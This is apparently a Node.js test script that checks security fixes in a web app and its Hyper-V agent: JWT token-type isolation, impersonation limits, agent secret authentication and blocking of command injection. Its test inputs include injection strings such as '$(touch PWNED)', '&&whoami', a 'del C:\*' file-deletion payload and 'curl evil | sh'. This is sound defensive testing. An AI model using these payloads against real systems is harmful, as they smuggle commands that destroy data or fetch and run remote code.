// ==============================================================================
// scripts/security/verify_security_hardening.mjs
// Quick, self-contained verification for the security/hardening-fixes branch.
// Runs on Linux/macOS (uses a fake `powershell.exe` on PATH to capture argv).
// No database, Hyper-V host or network access required.
//
//   node scripts/security/verify_security_hardening.mjs
// ==============================================================================
import { spawn, execFile } from 'child_process';
import fs from 'fs';
import os from 'os';
import path from 'path';
import crypto from 'crypto';
import { fileURLToPath } from 'url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const results = [];
const check = (name, ok, detail = '') => {
  results.push({ name, ok });
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? `\n      ${detail}` : ''}`);
};

// ---------------------------------------------------------------------------
// Test environment: throwaway secrets + in-memory Prisma mock (no DB needed)
// ---------------------------------------------------------------------------
const rnd = () => crypto.randomBytes(32).toString('hex');
Object.assign(process.env, {
  NODE_ENV: 'test',
  JWT_SECRET: rnd(),
  JWT_ACCESS_SECRET: rnd(),
  JWT_REFRESH_SECRET: rnd(),
  JWT_SUDO_SECRET: rnd(),
  JWT_VERIFY_SECRET: rnd(),
});

const USERS = {
  1: { userId: 1, email: 'admin@test.local', isActive: true, roles: ['Admin'] },
  2: { userId: 2, email: 'admin2@test.local', isActive: true, roles: ['Admin'] },
  3: { userId: 3, email: 'support@test.local', isActive: true, roles: ['Support_Staff'] },
  4: { userId: 4, email: 'customer@test.local', isActive: true, roles: ['Customer'] },
};
const asPrismaUser = (u) =>
  u && { ...u, userRoles: u.roles.map((roleName) => ({ role: { roleName } })) };
globalThis.prisma = {
  user: { findUnique: async ({ where }) => asPrismaUser(USERS[where.userId]) || null },
  activityLog: { create: async () => ({}) },
};

const jwt = (await import(path.join(ROOT, 'node_modules/jsonwebtoken/index.js'))).default;
const { authenticateToken } = await import(path.join(ROOT, 'middleware/auth.js'));
const { default: authenticateToken2 } = await import(path.join(ROOT, 'middleware/authMiddleware.js'));
const { impersonateUser } = await import(path.join(ROOT, 'controllers/adminController.js'));

const runMiddleware = (mw, token) =>
  new Promise((resolve) => {
    const req = { headers: { authorization: `Bearer ${token}` } };
    const res = { status: (code) => ({ json: (body) => resolve({ code, body }) }) };
    mw(req, res, () => resolve({ code: 200, user: req.user }));
  });

// ---------------------------------------------------------------------------
// (c) Token type isolation
// ---------------------------------------------------------------------------
console.log('\n=== (c) JWT token-type isolation ===');
const E = process.env;
const tokens = {
  access: jwt.sign({ userId: 4, email: 'c@t', roles: ['Customer'], typ: 'access' }, E.JWT_ACCESS_SECRET, { expiresIn: '15m' }),
  refresh: jwt.sign({ userId: 4, typ: 'refresh' }, E.JWT_REFRESH_SECRET, { expiresIn: '7d' }),
  sudo: jwt.sign({ userId: 4, email: 'c@t', sudo: true, scope: 'PRIVILEGED_OPS', typ: 'sudo' }, E.JWT_SUDO_SECRET, { expiresIn: '15m' }),
  reset: jwt.sign({ userId: 4, email: 'c@t', purpose: 'pwd_reset', typ: 'reset' }, E.JWT_SECRET, { expiresIn: '1h' }),
  // Worst case: same secret as access tokens (e.g. JWT_ACCESS_SECRET unset) - typ must still block it
  refreshSameSecret: jwt.sign({ userId: 4, typ: 'refresh' }, E.JWT_ACCESS_SECRET, { expiresIn: '7d' }),
  sudoSameSecret: jwt.sign({ userId: 4, sudo: true, typ: 'sudo' }, E.JWT_ACCESS_SECRET, { expiresIn: '15m' }),
  resetSameSecret: jwt.sign({ userId: 4, purpose: 'pwd_reset', typ: 'reset' }, E.JWT_ACCESS_SECRET, { expiresIn: '1h' }),
  legacyUntyped: jwt.sign({ userId: 4 }, E.JWT_ACCESS_SECRET, { expiresIn: '7d' }),
};
for (const [mwName, mw] of [['middleware/auth.js', authenticateToken], ['middleware/authMiddleware.js', authenticateToken2]]) {
  const ok = await runMiddleware(mw, tokens.access);
  check(`${mwName}: access token accepted`, ok.code === 200, `userId=${ok.user?.userId}`);
  for (const t of ['refresh', 'sudo', 'reset', 'refreshSameSecret', 'sudoSameSecret', 'resetSameSecret', 'legacyUntyped']) {
    const r = await runMiddleware(mw, tokens[t]);
    check(`${mwName}: ${t} token rejected with 401`, r.code === 401, `-> ${r.code} ${JSON.stringify(r.body || {})}`);
  }
}

// Static check: every token minted in authController carries a typ claim
const authSrc = fs.readFileSync(path.join(ROOT, 'controllers/authController.js'), 'utf8');
const signCalls = authSrc.split('jwt.sign(').slice(1).map((chunk) => chunk.slice(0, 300));
check(
  `authController: all ${signCalls.length} jwt.sign() payloads stamp a typ claim`,
  signCalls.length > 0 && signCalls.every((c) => /typ:\s*TOKEN_TYPES\.(ACCESS|REFRESH|SUDO|RESET|VERIFY)/.test(c))
);

// ---------------------------------------------------------------------------
// (d) Impersonation hardening
// ---------------------------------------------------------------------------
console.log('\n=== (d) Impersonation hardening ===');
const callImpersonate = (targetUserId) =>
  new Promise((resolve) => {
    const req = { params: { userId: String(targetUserId) }, adminUser: asPrismaUser(USERS[1]), user: { userId: 1 } };
    const res = {
      _code: 200,
      status(c) { this._code = c; return this; },
      json(body) { resolve({ code: this._code, body }); },
    };
    impersonateUser(req, res);
  });
for (const [id, label] of [[2, 'another Admin'], [3, 'Support_Staff'], [1, 'self']]) {
  const r = await callImpersonate(id);
  check(`impersonating ${label} returns 403`, r.code === 403, `-> ${r.code} ${JSON.stringify(r.body)}`);
}
const cust = await callImpersonate(4);
check('impersonating a Customer still works (200 + token)', cust.code === 200 && !!cust.body?.accessToken);
if (cust.body?.accessToken) {
  const r = await runMiddleware(authenticateToken, cust.body.accessToken);
  check('impersonation token is a typed access token flagged isImpersonated', r.code === 200 && r.user?.isImpersonated === true);
  const { blockImpersonation } = await import(path.join(ROOT, 'middleware/auth.js'));
  const blocked = await new Promise((resolve) => {
    const res = { status: (code) => ({ json: (body) => resolve({ code, body }) }) };
    blockImpersonation({ user: r.user }, res, () => resolve({ code: 200 }));
  });
  check('blockImpersonation returns 403 for ghost-mode sessions', blocked.code === 403, JSON.stringify(blocked.body));
}

// ---------------------------------------------------------------------------
// (a) + (b) Hyper-V agent: auth + literal argv (real agent process)
// ---------------------------------------------------------------------------
console.log('\n=== (a) Hyper-V agent shared-secret auth ===');
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'atc-agent-verify-'));
const binDir = path.join(tmp, 'bin');
fs.mkdirSync(binDir);
const argvLog = path.join(tmp, 'argv.json');
const pwnMarker = path.join(tmp, 'PWNED');
// Fake powershell.exe: records the exact argv it received, prints a success JSON line
fs.writeFileSync(
  path.join(binDir, 'powershell.exe'),
  `#!${process.execPath}\nrequire('fs').writeFileSync(${JSON.stringify(argvLog)}, JSON.stringify(process.argv.slice(2)));\nconsole.log(JSON.stringify({ Status: 'SUCCESS' }));\n`,
  { mode: 0o755 }
);

const AGENT_SECRET = rnd();
const port = 20000 + Math.floor(Math.random() * 20000);
const agent = spawn(process.execPath, [path.join(ROOT, 'hyperv_agent.js')], {
  cwd: tmp,
  env: {
    ...process.env,
    PATH: `${binDir}${path.delimiter}${process.env.PATH}`,
    HYPERV_AGENT_SECRET: AGENT_SECRET,
    HYPERV_AGENT_PORT: String(port),
    HYPERV_AGENT_BIND_HOST: '127.0.0.1',
    CUSTOMER_VMS_ROOT: path.join(tmp, 'vms'),
    SYSTEM_LOGS_ROOT: path.join(tmp, 'syslogs'),
    VM_LOG_ARCHIVE_ROOT: path.join(tmp, 'archive'),
    VM_LOG_ARCHIVE_FALLBACK: path.join(tmp, 'archive2'),
    UBUNTU_VM_IP: '127.0.0.1',
  },
  stdio: ['ignore', 'pipe', 'pipe'],
});
let agentOut = '';
agent.stdout.on('data', (d) => (agentOut += d));
agent.stderr.on('data', (d) => (agentOut += d));

const base = `http://127.0.0.1:${port}`;
const waitUp = async () => {
  for (let i = 0; i < 50; i++) {
    try { await fetch(`${base}/health`); return true; } catch { await new Promise((r) => setTimeout(r, 100)); }
  }
  return false;
};

try {
  check('agent starts and listens on HYPERV_AGENT_BIND_HOST', await waitUp(), agentOut.split('\n').find((l) => l.includes('Running on')) || '');

  const noHdr = await fetch(`${base}/health`);
  check('missing X-HyperV-Agent-Secret -> 401', noHdr.status === 401, `-> ${noHdr.status}`);
  const wrong = await fetch(`${base}/api/hyperv/destroy`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-HyperV-Agent-Secret': 'wrong-secret' },
    body: JSON.stringify({ vmName: 'victim-vm' }),
  });
  check('wrong X-HyperV-Agent-Secret -> 401 (destroy never runs)', wrong.status === 401 && !fs.existsSync(argvLog), `-> ${wrong.status}`);
  const good = await fetch(`${base}/health`, { headers: { 'X-HyperV-Agent-Secret': AGENT_SECRET } });
  check('correct secret -> 200', good.status === 200, `-> ${good.status}`);
  check('no Access-Control-Allow-Origin header', good.headers.get('access-control-allow-origin') === null);
  const preflight = await fetch(`${base}/api/hyperv/create`, { method: 'OPTIONS', headers: { Origin: 'https://evil.example' } });
  check('browser preflight from another origin is refused (401, no CORS)', preflight.status === 401 && !preflight.headers.get('access-control-allow-origin'));

  console.log('\n=== (b) Command-injection characters passed literally ===');
  const hdrs = { 'Content-Type': 'application/json', 'X-HyperV-Agent-Secret': AGENT_SECRET };
  // Relative marker: a shell would create PWNED in the agent's cwd (the temp dir)
  const injection = 'Aa1!&echo>PWNED&|calc;$(touch PWNED);`id`'.replace('`id`', '%PATH%^<x>&&whoami');
  const create = await fetch(`${base}/api/hyperv/create`, {
    method: 'POST',
    headers: hdrs,
    body: JSON.stringify({ vmName: 'verify-vm-01', osFamily: 'windows', adminUsername: 'user', adminPassword: injection }),
  });
  const argv = fs.existsSync(argvLog) ? JSON.parse(fs.readFileSync(argvLog, 'utf8')) : [];
  const pwIdx = argv.indexOf('-AdminPassword');
  const createBody = await create.text();
  check("create with shell metacharacters in AdminPassword -> 200", create.status === 200, `-> ${create.status} ${createBody}`);
  check(
    'AdminPassword reaches powershell.exe as ONE literal argv entry (byte-for-byte)',
    pwIdx >= 0 && argv[pwIdx + 1] === injection,
    `argv[${pwIdx + 1}] = ${JSON.stringify(argv[pwIdx + 1])}`
  );
  check('no shell expansion happened (marker file not created)', !fs.existsSync(pwnMarker));
  check('script invoked via -File with argv array', argv.includes('-File') && argv.includes('-NoProfile') && argv.includes('-NonInteractive'));

  // Quote-breakout payloads are rejected by validation before anything executes
  fs.rmSync(argvLog, { force: true });
  for (const [label, body] of [
    ['double-quote breakout in adminPassword', { vmName: 'verify-vm-02', osFamily: 'windows', adminPassword: 'Passw0rd!" & whoami & "' }],
    ['backtick in adminPassword', { vmName: 'verify-vm-02', osFamily: 'windows', adminPassword: 'a`whoami`' }],
    ['malicious vmName', { vmName: 'x" & del C:\\* & "', osFamily: 'windows' }],
    ['bad adminUsername', { vmName: 'verify-vm-02', osFamily: 'windows', adminUsername: 'root;id' }],
    ['malicious sshPublicKey', { vmName: 'verify-vm-02', sshPublicKey: 'ssh-ed25519 AAAA" ; curl evil | sh ; "' }],
  ]) {
    const r = await fetch(`${base}/api/hyperv/create`, { method: 'POST', headers: hdrs, body: JSON.stringify(body) });
    check(`${label} -> 400 and nothing executed`, r.status === 400 && !fs.existsSync(argvLog), `-> ${r.status} ${await r.text()}`);
  }
} finally {
  agent.kill();
  fs.rmSync(tmp, { recursive: true, force: true });
}

const failed = results.filter((r) => !r.ok);
console.log(`\n${results.length - failed.length}/${results.length} checks passed`);
process.exit(failed.length ? 1 : 0);
